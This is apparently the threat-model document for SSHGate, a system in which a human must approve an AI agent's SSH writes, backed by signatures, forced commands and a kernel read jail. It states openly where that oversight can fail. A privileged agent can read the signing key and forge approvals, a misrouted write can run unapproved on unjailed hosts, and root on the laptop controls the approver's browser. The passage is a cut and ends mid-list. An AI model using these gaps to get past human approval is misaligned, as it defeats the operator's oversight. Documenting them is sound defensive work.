# SSHGate — threat model (read this first)

Short and honest, no marketing. It states what SSHGate actually enforces, what it
only routes, and what it does **not** stop. Each claim points at the reference doc
or the code it comes from, so nothing here overstates. For the full reasoning see
[`design.md`](design.md),
[`approval-architecture.md`](approval-architecture.md),
[`FUTURE.md`](FUTURE.md), and
[`security-readonly-bypass.md`](security-readonly-bypass.md).

## The boundary — what actually enforces

**The security boundary is the signature plus the OpenSSH forced command, checked
on each remote server. The read/write classifier only *routes*; it is not the
wall.**

- SSHGate's dedicated key is pinned on every remote to a forced command
  (`restrict,command="~/.sshgate-gate/gate"`, plus `no-pty,no-port-forwarding,no-X11-forwarding,
  no-agent-forwarding`; `restrict` also denies `~/.ssh/rc` execution and any future OpenSSH
  capability). **OpenSSH enforces this server-side**: that key can only
  ever invoke the gate — never a shell or an arbitrary program.
  (`design.md` §"Forced command and key pinning".)
- A **write** runs only if it carries a valid Ed25519 signature the gate verifies
  against the signing pubkey deployed on that host. No pubkey on the host
  (read-only / Tier 1) ⇒ no write can be signed ⇒ the gate refuses it
  locally, before any approval channel is even consulted.
- The signature carries a **bounded validity window** (admissible for at most 330 s
  of gate time: 300 s of validity plus a 30 s clock-skew allowance; expiry limits
  admission, not a command already running), a **per-host binding** (the target's
  TOFU-pinned host-key fingerprint), an **account binding (v0.4)** (envelope v2
  names the login account, and the gate of any other account refuses it; a v1
  signature names none, so the gate runs only admin verbs and network reads on
  one, see T2(i) below), **domain-separated signing
  contexts (v0.4)** (envelope v2 binds each signature to `exec`, `admin`, `xfer`, or
  `keyset` so a signature made for one purpose cannot verify as another), and
  **single-use admission**: on a v0.4+ gate, every admitted signature (v1 or v2)
  is recorded in the gate's preallocated nonce ledger (`~/.sshgate-gate/nonces.ledger`,
  with fallback `/tmp/.sshgate-ledger-<uid>` and boot/damage/header floors)
  before anything runs, and any second presentation is refused (`TESTING.md`
  §4.4; see §"Single-use admission, versioned key sets, and signing contexts"
  below for the named residuals and pre-v0.4 gate limits). A gate from v0.2.0 or
  older admits a signature again inside its window, so update every gate.

That chain — forced command + signature verification + host binding + single-use
admission — is what a skeptical reader should evaluate. It holds independently on
each remote and does not depend on the agent, the laptop, or Telegram behaving.

## What is enforced, and where

| Control | Enforced by | Where it runs |
|---|---|---|
| Key can only invoke the gate (no shell) | OpenSSH forced command | remote server |
| Write requires a valid signature (single-use, domain-separated on v0.4+) | gate signature check + nonce ledger | remote server |
| An unsigned read needs a lease from the signer (v0.4+, **only on servers where you turn it on**, T11) | gate lease check | remote server |
| Read-only host refuses all writes | gate (no pubkey present) | remote server |
| Per-host binding + bounded TTL on a signed write (plus the account, in envelope v2 on v0.4+) | gate ⇄ signer | remote + signer |
| A read cannot change host files, reach local daemons over Unix sockets, or touch other processes | kernel read jail (namespaces, read-only mounts, Landlock, seccomp) | remote server, **only on hosts that support it** (see below) |
| Inline secret redaction of command output | gate redactor | remote server |
| Human approval of a write | signer (Telegram tap / hosted signer) | operator machine or hosted host |
| Read-vs-write **routing** | shared classifier (fail-closed) | MCP + gate |

The last row is **routing**, not enforcement: the classifier decides whether
a command needs a signature. If it wrongly calls a write a "read", that command
runs without approval. On a host with the read jail, the jail then limits what
that misjudged command can do; on a host without it, nothing does. That is why
the classifier and the jail are both discussed honestly below.

## What the classifier is, and is not

- **Is:** a **fail-closed heuristic** over `/bin/sh` syntax and each allowlisted
  tool's write/exec-capable flags. Anything not affirmatively a known-safe read —
  unknown binaries, pipes into non-reads, redirects, `;`/`&&`/`||`, command
  substitution, `sudo` — collapses to *write* and is routed to approval.
  (`design.md` §"Read/write classification".)
- **Is not:** a proof. Reads are still handed to `/bin/sh` (inside the jail where
  there is one), so an obscure tool flag or a shell-parse mismatch can in principle
  let a command the classifier deemed "read" try to do more than read. The
  default-deny structure holds (unknown ⇒ write), but per-tool flag enumeration
  cannot be proven complete against every tool on every server. The structural
  answer SSHGate chose is the kernel read jail below: it does not make the
  classifier right, it limits what a wrong verdict can do.
  (`design.md` §"Read/write classification", `security-readonly-bypass.md`.)

## Tiers — what each one buys

- **Tier 1 — read-only.** The gate is deployed but no signing pubkey is
  pushed, so **writes are denied at the gate** — a real, server-side wall (a
  write literally cannot be signed). On the read side it is a *safety rail*: it
  still trusts the agent not to abuse read access (file enumeration, log
  harvesting, network use), and reads run without approval via the fail-closed
  classifier, inside the read jail where the host supports one. The fastest,
  lowest-trust on-ramp — not a full security posture.
- **Tier 2 — local Telegram signer.** The
  master key is isolated under a separate Unix user; writes need one phone tap.
  This is **a safety rail, not a hard wall**: it reliably catches mistakes and
  naïve prompt-injection and stops an *unprivileged* rogue agent, but an agent
  that can escalate privileges on the operator's machine (e.g. has `sudo`) can
  read the signing key directly and forge approvals. This caveat is load-bearing
  and surfaced to the operator, not buried. (`design.md` §"Install tiers",
  `approval-architecture.md`.)
- **Tier 3 — hosted signer boundary.** When the signer runs on a separate
  machine the agent cannot touch, the agent can only *ask* it to sign — it
  cannot read the key or forge an approval. **This is the only tier that is a hard
  boundary against a privileged rogue laptop agent.** It holds only if the agent
  has no login on that machine, and if people approve from a device that it
  doesn't control: an agent with root on the laptop also controls the browser
  there. TLS/DNS, backups, and secret distribution remain operator
  responsibilities. The database holds the TOTP secrets and session ids in
  readable form, so a copy of it lets somebody sign in as an approver. Hosted
  accounts are created only offline, by
  whoever controls the service account (`--bootstrap-operator`,
  `--bootstrap-admin`); there is no HTTP sign-up or first-factor enrollment.
  Admins can cancel pending requests but never approve, deny or count toward
  N; with step-up on, a cancel takes a fresh code as a vote does, and one code
  covers that session's cancels for five minutes. Each machine has its own key
  and owner (T9). (`design.md` §"Install tiers", `src/signer-server/README.md`,
  `plans/v0.2/hosted-admin-bootstrap.md`.)

## The kernel read jail (profile `ro-v1`)

Code: `src/gate/confine/` (the jail) and `src/gate/cmd/sshgate-gate/readjail.go`
(how a read is routed). All seven phases of work item 1 are shipped in v0.2.0;
see [BUILD-PLAN.md](BUILD-PLAN.md).

### Which hosts get it

A host gets the jail only if it has **both**:

- unprivileged **user namespaces** that are allowed to mount (stock Ubuntu 24.04
  blocks this through an AppArmor restriction until root lifts it, and some
  container-based VPSes and older distributions do not offer it), **and**
- **Landlock** (kernel ABI 1 or newer).

There is no partial jail: a host with only one of the two gets none. The rest of
the profile (seccomp, `mount_setattr`, a `/dev/shm` directory) is checked when the
jail is built for each read.

There is no separate probe: every read **attempts** the jail, and the attempt is
the test. When the jail cannot be set up, the gate sorts the failure into one of
two classes before the command ever starts:

- **Absent:** the host lacks the jail because of boot configuration, a
  root-only sysctl or LSM policy — user namespaces disabled, Ubuntu's AppArmor
  userns restriction refusing the jail's clone, a mount refused by an LSM, a
  kernel without Landlock, `mount_setattr` or seccomp filters, no `/dev/shm`.
  Nothing the agent controls can produce it.
- **Failed:** anything else, including every failure after the jail's own
  checks start and every unexplained errno.

An operator **pins** a host with `~/.sshgate-gate/gate doctor --pin --net=deny`
(or `--net=allow`, optionally `--accept-fs=network` or `--accept-fs=network,autofs`),
run as the gate's user from a normal shell, not through SSHGate. Doctor first
**rehearses** the pin: it builds fixtures in the gate directory (a file, a named
pipe, Unix and TCP listeners, a running process that is not its child, a file in
`/tmp`), runs a fixed probe menu inside the exact read jail the pin would give,
and checks every effect from outside. It writes the `jail` pin, mode 0600 and
atomically, only if every check passed; otherwise it exits 77 and writes nothing.
Run again with the same flags, it leaves the pin unchanged. The flags decide, not
the pin in place, so `--pin` also repairs a damaged pin or replaces a leftover
`jail-floor`. Without `--pin`, `gate doctor` reports the pin, the host's jail
features, its mounts, the rehearsal and what a read would do.

The pin is static config, like `gate.pub`: the read path only reads it, and it
must be a regular file owned by the gate's user, not group- or world-writable,
with one link and at most 4 KiB. Besides doctor, only a human-approved signed
write can change it. A pin that fails any check, or holds an unknown key or
value, is *damaged*.

A host can be pinned only if the read jail shows the gate directory. On a network
file system (or a block device over a network transport such as iSCSI or
NVMe-TCP) that needs `--accept-fs=network`. A gate directory on FUSE, ZFS,
`overlay`, or an indirect block device behind a loop device, `nbd`, `ublk`, or
`drbd` (or a device-mapper/md stack whose slaves include one or cannot be walked
to direct storage) cannot be pinned in this build: doctor says so, and reads
there stay classifier-only.

| | Absent | Failed |
|---|---|---|
| **Pinned** | denied, exit 77 | denied, exit 77 |
| **Unpinned** | runs **classifier-only**, audited `classifier` | denied, exit 77 |

A denial exits 77 with one `read jail unavailable` line on stderr, and the
command did not run, with one rare exception: if the jail fails after reporting
itself ready, the line says the read may have started and its result is not
trusted. A read whose session ends before the jail starts exits 143 instead. A
damaged pin denies every read. A read that **requires confinement** — any read on
a host pinned `net=allow`, any read carrying a signed network grant, or any read
wrapped in a `SSHGATE_READ1` envelope — never runs outside the jail. The fallback runs the
command once, only when the attempt provably never started it: the failure came
before the jail reported itself ready, and nothing was written.

On an unpinned host, a kernel feature that is missing, or a mount refused by an
LSM or AppArmor, now means classifier-only rather than a deny. Pin the host to
refuse instead. A leftover `jail-floor` file from earlier releases, with no `jail`
pin, denies every read (exit 77) until the host is re-pinned or the file is
removed: its operator asked never to run reads outside the jail. Under a valid
`jail` pin it is ignored.

On stock Ubuntu 24.04 (tested on 24.04.5), the AppArmor userns restriction
(`kernel.apparmor_restrict_unprivileged_userns=1`) refuses the jail's clone, so
unsigned reads there run classifier-only (and each read logs one AppArmor
`userns_create` denial in the kernel audit log). Install the explicit canonical
account profile `/etc/apparmor.d/sshgate-gate` targeting
`/home/<user>/.sshgate-gate/gate` (`root:root 0644`, loaded with
`sudo apparmor_parser -r -W`, see `docs/install-step-by-step.md` §5) to enable
kernel pinning while keeping `kernel.apparmor_restrict_unprivileged_userns=1`
active globally, or explicitly accept classifier-only reads with
`--accept-classifier-only`. Security limits of that profile: `<user>` owns the
gate binary, child processes (jailed reads and signed writes) inherit the
`sshgate-gate` label, and the profile scopes `userns` away from other accounts
rather than acting as a local-user boundary against `<user>`. Unloading the
profile on a pinned host causes all reads to fail closed (`exit 77`) until
reloaded or `~/.sshgate-gate/jail` is manually removed.

**Asking a host what reads get (and snapshot limits).** The unsigned
`SSHGATE_JAIL` verb (those exact bytes; answered before the key is loaded, so
read-only hosts answer it too, and not audited) makes one jail attempt of the
shell builtin `:`, with the environment cleared, and prints one JSON line: how
reads are enforced (`kernel`, `classifier` or `unavailable`), whether the host
is pinned, whether ordinary jailed reads have network, whether signed network
grants are supported (`net_grants`), the Landlock ABI, the read label, any
unmet label clauses, the reason for a denial, the unsafe mounts the jail could
not hide (they stay visible, read-only; mounts it did hide are not listed), the
pin's `accept_fs`, and `core_pattern`. The same caller could already read each
of these. No byte the agent sends runs: any other line is an ordinary command,
and on a read-only host an unknown command counts as a write and is denied. A
gate older than this verb answers it with exit 77 and no JSON.

The MCP stores complete `host_capability` observations (including
`enforcement: "unavailable"`) with a `probed_at` timestamp in `servers.json`
during provisioning and on `status`/`ping` refreshes (never restamping a prior
observation on `capability_error`, and never letting a stale refresh overwrite
a replacement registration or newer observation). **Snapshot limits:** a stored
`host_capability` snapshot — even a recent one, or a label prefix alone —
establishes neither effective networking nor how a particular command actually
ran (host kernel/sysctl/pin state can change between calls, and jailed daemon
reads never have network even under a `net=allow` pin). Persisted snapshots
never authorize execution; `run`/`run_batch` read results always report
per-command `enforcement: "unknown"`, and `await_approvals` rows omit
enforcement.

**Per-read network grants and envelopes.** Ordinary jailed reads have no
network by default. On a capable host pinned `net=allow`, `run(network:true)`
without `reveal` uses the pin-authorized confined-network envelope without
signing; `reveal` + `network` always stays signed and human-approved. On a
`net=deny` (or unpinned) capable host, `run(network:true, reason:"...")`
requires a human-approved signed network grant from a supported local signer
(never standing-grant auto-signed, never silently retried or fallen back to an
ordinary read). Signed network grants are single-command per approval (bounded by the
existing Ed25519 signature TTL and host-key fingerprint binding;
they stay v1 on the legacy socket path — single-use via the gate nonce ledger on
a v0.4+ gate with the named residuals below, and replayable inside their short
validity window on pre-v0.4 gates until updated) and are rejected for non-reads
and daemon reads.

**Provisioning ownership limits.** `sshgate add` and `sshgate xfer-rotate`
coordinate account-wide via an exclusive `~/.sshgate-provision.lock` directory
(mode `0700`, `owner.json` token, post-lock revalidation, ownership-checked
staging/writes, conditional SHA-256 `authorized_keys` rollback, and the gate's
exit-75 `SSHGATE_VERSION` busy guard). This serializes cooperating SSHGate
clients and prevents stale or lost-ownership attempts from clobbering another
installation, but is not a boundary against a malicious local user with shell
access to the same target account (who already owns `authorized_keys` and
`~/.sshgate-gate`). On uncertain remote outcomes (transport drop, cancelled
context, or `authorized_keys` conflict), SSHGate withholds destructive cleanup
and preserves `~/.sshgate-provision.lock` for manual operator inspection.

A small fixed list of `systemctl` and `docker` read verbs (for example
`systemctl status`, `docker ps`, `docker logs`) needs the daemon's Unix socket,
so these **daemon reads** run in the same `ro-v1` jail with three differences,
all scoped to the admitted client: they may open Unix stream sockets (and from
Landlock ABI 9 connect only to the admitted daemon sockets); only the admitted
client and its interpreter may be executed (no plugins, hooks or pagers); and
they may not create a `memfd`. A jailed daemon read never has network, whatever
the pin; below Landlock ABI 9 it can reach other Unix sockets (see the residual
risks). Just before the client runs, the jail re-checks every admitted object
(client, interpreter, sockets) against the inode admission held, so one
replaced in between is refused (`jail:failed:lane2id`); a daemon restart that
recreates its socket at that moment fails that one read. Only where a plain read
would run classifier-only (an unpinned host whose jail is Absent, the read not
required to run confined) does a daemon read run unjailed: shell-free, with the
same grammar, admission and closed environment, but with network and nothing
limiting which sockets it reaches or what it executes. A typed
grammar decides what counts as one: each verb has a fixed set of flags with
typed values and a bounded number of arguments, and any other line is an
ordinary read. The gate then runs its own canonical command, never the agent's
words: a fixed binary path, each flag in its long spelling, and a gate-chosen
prefix that fixes the daemon (`--no-pager --no-ask-password` for `systemctl`,
`--host=unix://<socket>` for `docker`). It runs without a shell, from `/`, with
a fixed minimal environment that also stops `docker` from reading the SSH
user's own `~/.docker` config (`src/gate/cmd/sshgate-gate/lane2.go`).

Before one runs, the gate admits its client
(`src/gate/cmd/sshgate-gate/lane2admit.go`). The binary,
every directory above it, its ELF interpreter (every symlink resolved), each
directory on its `DT_RPATH`/`DT_RUNPATH`, and the daemon socket must be owned by
root and replaceable by no other user; a pinned `docker_socket` must be owned by
the gate's user instead. A socket's own mode bits are not checked (they allow
connecting, not replacing it); its owner and the directories above it are. A
`docker` socket whose resolved name `docker --host` would rewrite (it trims
trailing white space) is refused, so the client dials the socket admitted. A
`systemctl` socket that is absent must lie under a directory only root can
write, so no other user can create it before the client connects. A relative,
empty or `$ORIGIN`-style search path, a loader audit module, or a library name
containing `/` is refused. ELF tags are read the way the loader reads them,
from the program headers at their mapped addresses, and a binary whose load
segments share a memory page is refused. A failed check refuses the read with
exit 77 (`gate: daemon read refused: <check>; nothing ran`, audited as
`lane2:admit:<check>`). Remember that `docker.sock` is root-equivalent: these
verbs are trusted to be read-only by their own design, not by the kernel.

`systemctl is-enabled` is not one of these verbs. For a service that has only a
SysV init script, it runs a helper program to answer, and a daemon read is not
meant to run other programs. It is an ordinary read: in the jail, plain
`systemctl is-enabled <unit>` cannot reach the service manager and fails
(`Failed to connect to bus`). `systemctl --root=/ is-enabled <unit>` and
`SYSTEMD_OFFLINE=1 systemctl is-enabled <unit>` answer from the unit files
instead, and in the jail they print the same result as an unjailed run, for
native units and SysV services alike. The gate never rewrites a command to
make it work: a clear failure is better than a silently wrong answer.

Signed writes and the admin verbs (`SSHGATE_REVOKE`, `SSHGATE_UPDATE`,
`SSHGATE_XFER_*`) run exactly as before, unconfined; a jail problem never
blocks them. Signed reads (for example an approved secret-reveal) are jailed
like any other read.

### What a jailed read cannot do

Inside the jail the command gets its own user, mount and IPC namespaces (it stays
in the host's PID namespace, so `ps` and `top` still show host processes), a
read-only view of the host filesystem, Landlock, and a seccomp filter that rules
on every syscall. The jail checks the state it built before the command starts
and refuses the read if any check fails. With that, a jailed read **cannot**:

- write, create, delete or rename a file, or change file metadata (mode, owner,
  timestamps, extended attributes) anywhere on the host, including writing into
  or resizing an existing named pipe (FIFO);
- connect to a local daemon over a Unix socket, or reach the host's System V or
  POSIX IPC objects or kernel keyrings. The exception is a daemon read: it
  connects to its admitted daemon, and below Landlock ABI 9 to any path socket
  its user may (below ABI 6, abstract sockets too);
- signal, trace or re-tune (priority, CPU affinity) a process outside the jail,
  or read its memory, file descriptors or environment (so tools such as `lsof`
  cannot see which process holds a file or socket);
- change mounts, namespaces or sysctls, or use any capability in the host's
  user namespace.

The gate process itself is also shielded while a jailed read runs: right after
the read's jail starts, the gate makes itself non-dumpable. The gate's own
`/proc` entries (its file descriptors to the SSH session, its environment, and
the session's redaction key in its memory) then need `CAP_SYS_PTRACE`, so
another process of the same user outside the jail cannot reach them through
the gate. This does not cover the jailed command: see "What SSHGate does NOT
protect against". A gate binary its owner cannot read is not dumpable from the
start; such a gate refuses every jailed read, and doctor says so.

### What a jailed read can still do

- **Use the network, where the pin or a signed grant allows it.** A jailed read
  cannot open a TCP or UDP socket unless the host is pinned `net=allow` or the
  read carries a verified signed network grant. A grant forces a strict jailed
  run: an unavailable jail or an unmet clause refuses the read, never falls back.
  The unsigned `SSHGATE_READ1 confined[,net] <cmd>` envelope also requires a
  strict jailed run, but never grants network. Its `net` flag requires a valid
  `net=allow` pin at admission, or exit 77; admission and execution use the same
  pin snapshot. Daemon reads refuse both a signed network grant and an envelope
  `net` flag with exit 77 (`gate: network is not available for daemon-read verbs`),
  regardless of the pin or jail availability. An ordinary read with network can
  send data out, or talk to a local TCP service (a database, an admin HTTP endpoint)
  and make that service change state. A classifier-only read on a host without
  the jail keeps network: nothing removes it there.
- **Read anything the SSH user can read.** That includes the host's `/tmp` and
  `/var/tmp`, which stay visible **read-only** (they are not emptied), other
  users' world-readable files, and process command lines. Redaction is the only
  thing between those bytes and the agent.
- **Write to its own scratch space.** The only writable places are a private
  64 MiB tmpfs at `/dev/shm` (`TMPDIR`, `TMP`, `HISTFILE` and the `XDG_*`
  directories point there), thrown away when the read ends, and `/dev/null`.
  A tool that insists on writing to `/tmp` fails.

Small visible differences: files owned by users the jail does not map may list as
`nobody`/`65534` (access is unchanged), and tools that need privileges the jail
removes (`sudo`, `dmesg` on a restricted host, `iptables -L`) do not work.

### Residual risks (accepted, stated plainly)

These accepted residual risks are outside what a kernel read jail can promise
and are published alongside the `read-only (kernel)` contract below.

**Published `read-only (kernel)` contract.** On a capable host pinned `net=deny`
with no unmet label clauses, `gate doctor` and `SSHGATE_JAIL` report the host
capability label `read-only (kernel)`. A read on a host labelled
`read-only (kernel)`:

- **Files:** cannot change file contents, metadata or directories on any
  reachable filesystem, except its private `/dev/shm`; cannot open device nodes
  other than the six re-bound ones, or write any of them except `/dev/null`;
  cannot write or resize an existing host FIFO. Mounts of filesystem types not on
  the reviewed read-safe list are hidden unless the pin's `accept_fs` opts
  network filesystems or `autofs` in.
- **Local daemons:** cannot contact them over sockets of any family or through
  filesystems that forward to a daemon; host System V/POSIX IPC and kernel
  keyrings are inaccessible.
- **Other processes:** cannot signal, trace or retune a process outside the
  jail, or read its memory, file descriptors or environment.
- **Kernel settings:** cannot change mounts, namespaces or sysctls, or use any
  capability in the initial user namespace.
- **Network:** cannot open an IPv4/IPv6 socket unless approved, and an approval
  removes the label for that run (or for the host when pinned `net=allow`).

**Not covered (stated on the same page):** kernel bugs; module autoload; crash
dumps to a socket `core_pattern` handler (or to a pipe `core_pattern` handler
when the gate inherits a hard `RLIMIT_CORE` limit of 0); page cache and shared
machine resources (including CPU-timer accounting on other processes); shared
file locks; FIFO drain by reading; filesystem housekeeping a read can trigger;
exposure of a hidden mount by something outside the read; root-registered fixed
`binfmt_misc` interpreters; abstract socket name squatting; remote-server or
network-storage I/O and server-side effects on mounts admitted via
`accept_fs=network`; automount with `accept_fs=autofs`; driver-specific proc and
sysfs side effects; notification events and kernel log lines; data the SSH user
can already read; declared fidelity losses; best-effort cleanup of descendants;
audit and output stalls on a stalled filesystem; the daemon-read verbs (own
label); classifier-only and unpinned hosts; signed writes, which run unconfined
by design.

Detailed per-layer residuals:

- **Hosts without the jail run reads classifier-only.** Every classifier bypass
  in [`security-readonly-bypass.md`](security-readonly-bypass.md) is live there,
  and reads keep network. Pin the host if you would rather refuse reads.
- **Network is open on hosts pinned `net=allow`** (see above). Anything
  reachable over TCP/UDP from the host is reachable from a read there,
  including local services that act on requests.
- **On an unpinned host, a mount the jail cannot hide stays visible.** The jail hides, with an empty
  read-only cover, every mount whose filesystem type is not on a reviewed
  read-safe list (FUSE, network filesystems such as NFS or SMB, `overlay`,
  unknown types) or that sits on a loop, network or other indirect block device.
  When it cannot place a cover — for example the root filesystem itself is
  `overlay` (containers) or ZFS, or the mount sits below a directory the SSH user
  cannot enter and the jail cannot cover a parent — an unpinned read that does
  not require confinement still runs, and the mount stays visible. It is still
  read-only, but the program or remote server behind it (a FUSE daemon, an NFS
  server) sees the read and may act on some requests that the read-only flags do
  not stop. The audit record lists the gap in `label_clause_unmet`. On a pinned
  host, or for a read that requires confinement, the run is strict: an uncovered
  mount refuses the read before it starts.
- **Something outside the read can expose a hidden mount while it runs.** The
  covers are placed when the read starts. If another process — another user,
  root, an approved write, or the same account used outside SSHGate — renames a
  directory out from under a cover while the read runs, the mount below it
  becomes reachable from the read. The agent's own unsigned reads cannot do this
  (they are jailed read-only).
- **Reading a named pipe consumes its data.** A jailed read cannot write into an
  existing host FIFO, but it can open one it is allowed to read and drain the data
  another process wrote into it. That read is destructive: the intended reader
  never gets those bytes. There is no way to allow reading a FIFO without this.
- **Locks.** A read can take shared file locks (`flock` shared, `fcntl` read
  locks) on files it can read. They block a writer that wants an exclusive lock
  for as long as the read runs, and reads have no gate-side time limit.
- **Crashes, core dumps and kernel logs.** A crashing read can write lines to the
  kernel log and journal. Core files are never written (the filesystem is
  read-only). A pipe `core_pattern` handler (systemd-coredump, apport) is skipped
  only when the read inherits a hard core limit of at least 1, which the jail
  then lowers to 1; if the gate inherits a hard limit of 0, the kernel still runs
  the pipe handler and it receives the read's memory dump outside the jail. On
  kernel 6.17 or newer, a `core_pattern` that sends cores to a socket handler
  also receives the dump.
- **Process lifecycle.** Cleanup of a read's child processes is best effort with a
  five-second deadline. If the gate is killed, a read forks faster than cleanup
  can follow, or cleanup fails, jailed descendants can keep running. They stay
  confined, but nothing bounds them: reads have no execution deadline, and a root
  SSH user is not held by the process-count limit.
- **Output and audit stalls.** The gate writes its audit record synchronously.
  If the audit log's filesystem stalls (a hung NFS mount, a failing disk), the
  gate can hang after the command has finished. If the gate's own output goes to
  a regular file on a stalled filesystem, the gate can hang after a cancellation.
- **Shared machine resources.** CPU, memory, page cache and similar quotas are
  shared with the host. A read can slow the host, or evict a file's cached pages
  (a performance effect, no data change). CPU-time timers can affect other
  processes' timer accounting.
- **Opted-in mounts (`accept_fs=network` and `accept_fs=autofs`).** Pinning
  `accept_fs=network` admits network filesystems (such as NFS or SMB) and
  network-backed block transports (such as iSCSI or NVMe-TCP) read-only inside
  the jail even when `net=deny`; reads against those mounts still generate
  host-initiated network I/O and the remote server sees the read and may record
  or react to it. Pinning `accept_fs=autofs` admits `autofs` mounts, so
  traversing a path there can trigger a host automount.
- **Side effects of reading.** Some reads are not inert: filesystem watchers
  (inotify/fanotify) see them; some driver-specific `/proc` and `/sys` entries
  change when read (for example, as root, opening `/proc/net/rpc/*/channel`
  increments the kernel cache reader counter while held); filesystems can do
  housekeeping on access (for example XFS releasing preallocated space, btrfs
  repairing a damaged copy, reacting to on-disk corruption the read runs into,
  or per-descriptor `fsync`/`fdatasync`/`sync_file_range` flushing an
  already-reachable open read-only descriptor; whole-filesystem sync via `sync`,
  `syncfs`, `quotactl`, and `quotactl_fd` is denied by seccomp).
- **Kernel boundaries.** "Cannot" means "cannot without a kernel bug". On kernels
  before 6.14 a read can make the kernel try to load a module. A binary format
  handler that root registered with a fixed interpreter runs that interpreter even
  if it lives on a hidden mount. A read can squat an abstract Unix socket name so a
  daemon starting at that moment cannot bind it.
- **Declared fidelity losses (read-only jail trade-offs).** Certain read tools
  behave more narrowly inside the jail by design: `df` shows the private
  `/dev/shm` tmpfs; `ss` falls back to `/proc` when `NETLINK_SOCK_DIAG` is
  denied; `lsof` and `pidof <exe-path>` cannot read other processes' `/proc`
  links across the user namespace; `dmesg` is denied when `dmesg_restrict=1`
  because `CAP_SYSLOG` is dropped; on hosts whose `net.ipv4.ping_group_range`
  excludes the SSH user's GID (e.g. stock Ubuntu 24.04 / Debian 12 `1 0`),
  `ping` fails even under `net=allow` because `NO_NEW_PRIVS`, capability drop,
  and seccomp `SOCK_RAW` deny intentionally block raw ICMP sockets; and below
  Landlock ABI 6 (where seccomp restricts `kill` to `pid == 0` or `sig == 0`
  and denies `tkill`/`tgkill`), multi-threaded tools that signal their own
  explicit PID at shutdown (such as BIND 9.18 `dig`/`nslookup` in
  `isc_app_ctxshutdown`) abort with `kill: Operation not permitted` even after
  receiving their DNS answer under `net=allow` (Landlock ABI 6+ scopes signals
  in-kernel and runs them cleanly, though BIND 9.18 `dig`/`nslookup` still log
  a non-fatal `net.c:try_proto(): socket(): Operation not permitted` warning on
  stderr because ordinary-route seccomp intentionally denies its startup
  `AF_UNIX` probe while returning exit 0 and the DNS answer on stdout).
- **SELinux context display (`STAT-SELINUX-RO-MOUNT`).** On SELinux-enforcing
  hosts, remounting `/sys/fs/selinux` read-only inside the jail causes
  `libselinux` (`is_selinux_enabled()`) to report disabled, so `stat` omits the
  `Context:` line and `id` omits the trailing `context=...` field while
  reporting all other metadata and identity fields identically.
- **Daemon reads talk to a root-equivalent daemon.** `docker.sock` access is
  root-equivalent; a daemon read's safety rests on the read-only nature of the
  allowlisted verbs and their typed grammar, not on the kernel.
- **The loader route** (`R-L2-LOADER-ROUTE`). Inside a daemon read, the admitted
  interpreter may run any readable ELF on an exec-capable mount
  (`ld.so /usr/bin/id`). Reaching it needs code execution inside the client
  first, which the agent does not get: it controls only grammar-checked
  arguments of a fixed client that never invokes the loader on another binary,
  and code running inside the client already holds the daemon socket. Narrow
  `EXECUTE` exists to stop the client's own exec features. A test fails if the
  route ever closes, so this text cannot go stale.
- **Socket targets below Landlock ABI 9** (`R-L2-SOCKET-BELOW-ABI9`). Only from
  ABI 9 can the jail pin which socket a daemon read connects to; below it, the
  client may connect to any path socket the SSH user may, though its target is
  the client's pinned endpoint, never an agent choice. **Abstract sockets below
  ABI 6** likewise (`R-L2-ABSTRACT-BELOW-ABI6`).
- **Root's systemctl needs both of its sockets admitted.** It tries systemd's
  private socket first and does not fall back to the bus when Landlock denies
  the private one; admission never produces that state, since it admits every
  present endpoint.
- **Unpinned hosts without a jail** still run daemon reads unjailed (the
  classifier-only fallback), with the grammar, admission and closed
  environment, and with network.
- **The daemon-read client's dependency closure is trusted.** Admission refuses
  search paths, interpreters and sockets another user could replace; it does
  not certify the installed packages. The libraries the system loader finds
  through its cache and `/etc/ld.so.preload`, and the client's own code, are
  trusted as installed. In the same spirit, admission reads the dynamic table
  where the kernel maps it, but it does not model every way a binary crafted by
  root could make the loader see different program headers (for example a
  `PT_PHDR` that disagrees with where the kernel maps them). Only a trusted
  owner can install such a client.
- **Proof gaps.** Every jail protection has a test that fails when the protection
  is removed (`TESTING.md` §12), but a few are proved only by the error the kernel
  returns, not by observing the effect (for example the page-migration calls,
  which need a machine with two NUMA nodes to observe). Race-detector builds
  never run under the jail's seccomp filter: the tests run the rehearsal's
  selftest from a separate non-race build.

## Single-use admission, versioned key sets, and signing contexts (v0.4)

This section describes the v0.4 gate. A host with an older gate has none of it
until its gate is updated.

On a v0.4+ gate, every verified `SSHGATE_SIG` envelope (v1 or v2) is admitted at
most once per account (T2(i)) through the gate's preallocated nonce ledger
(`<gateDir>/nonces.ledger`, fallback `/tmp/.sshgate-ledger-<uid>`, boot floor
`time.Now() − CLOCK_BOOTTIME`, damage floor `min(ctime, now)` persisted once with
`(inode, ctime)`, and header floor written and synced before any corrupt-file
zeroing), keyed by
`sha256("sshgate-ledger-v1\x00" ‖ SigningBytes(payload))`, with `now < exp`
re-checked after the record is durable. `gate.pub` may hold a versioned key set
(`format: "sshgate-keyset-v1"`, 1–4 keys, derived `kid`, role `sign` or `lease`,
monotonic `seq`), updated only via `SSHGATE_KEYSET` under `gate.pub.lock` with
both authority (a `sign` key kept in both sets) and possession (every added key)
signatures over the `keyset` context. An update names one host and one account.
A key set never takes a low-order public key, under which anyone can make a
signature that verifies. `SSHGATE_UPDATE` enforces the
`SSHGATE_GATE_CAPS{keyset1}` downgrade guard while `gate.pub` is a keyset.
Envelope v2 domain-separates `exec`, `admin`, `xfer`, and `keyset` (reserving
`manifest`; `lease` and `lease-use` are for the read lease, T11).

### Trust-boundary properties and named residuals (v0.4)

- **T1 — The agent still cannot approve.** No tool, command or request of an
  agent approves anything. An agent that asks the signer itself (T12) gets a
  signature only after a person's approval. `SSHGATE_KEYSET` requires signatures from keys the agent never
  holds, and the signer makes them only for an approved key set change (T8);
  `run` refuses the `SSHGATE_` prefix. The unsigned probes change
  nothing: `SSHGATE_KEYSET_STATUS` reports key ids and roles, the key set's
  sequence number and digest, and the ledger's state (never a key), and
  `SSHGATE_JAIL`'s `sig_v2` reports a capability. Both also report the account
  that the gate runs as.
- **T2 — Replay is closed, with these named residuals:**
  - **(a) Backward gate clock step (> 30 s):** a signature whose ledger slot has
    been reused can be re-admitted inside its original validity window. This
    includes a record freed because it is dated 360 s or more in the future
    (so a backward step cannot fill the ledger and lock the operator out).
    Floors have no 30 s allowance: a floor ahead of the clock is lowered to the
    clock. So when the signer's clock is `d` seconds ahead of the gate's, a step
    of more than `30 − d` seconds is enough after a floor was lowered. Same
    class as the existing wall-clock residual below; forward clock steps are
    safe because a reused slot's signature has already expired.
  - **(b) Another process in the account deletes, replaces, or rewrites
